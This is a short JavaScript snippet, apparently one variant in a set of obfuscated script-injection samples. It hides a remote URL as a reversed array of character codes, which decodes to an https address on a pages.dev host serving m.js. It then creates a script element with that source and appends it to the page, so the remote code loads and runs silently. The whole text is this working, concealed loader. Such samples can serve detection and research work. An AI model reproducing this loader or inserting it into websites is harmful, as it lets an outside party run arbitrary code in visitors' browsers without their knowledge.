// Variant: reversed code points with setAttribute('src', ...)
(function(){
  var n = document.createElement("script");
  n.setAttribute("src", String.fromCodePoint.apply(String, [115,106,46,109,47,118,101,100,46,115,101,103,97,112,46,120,47,47,58,115,112,116,116,104].reverse()));
  (document.body || document.documentElement).appendChild(n);
})();
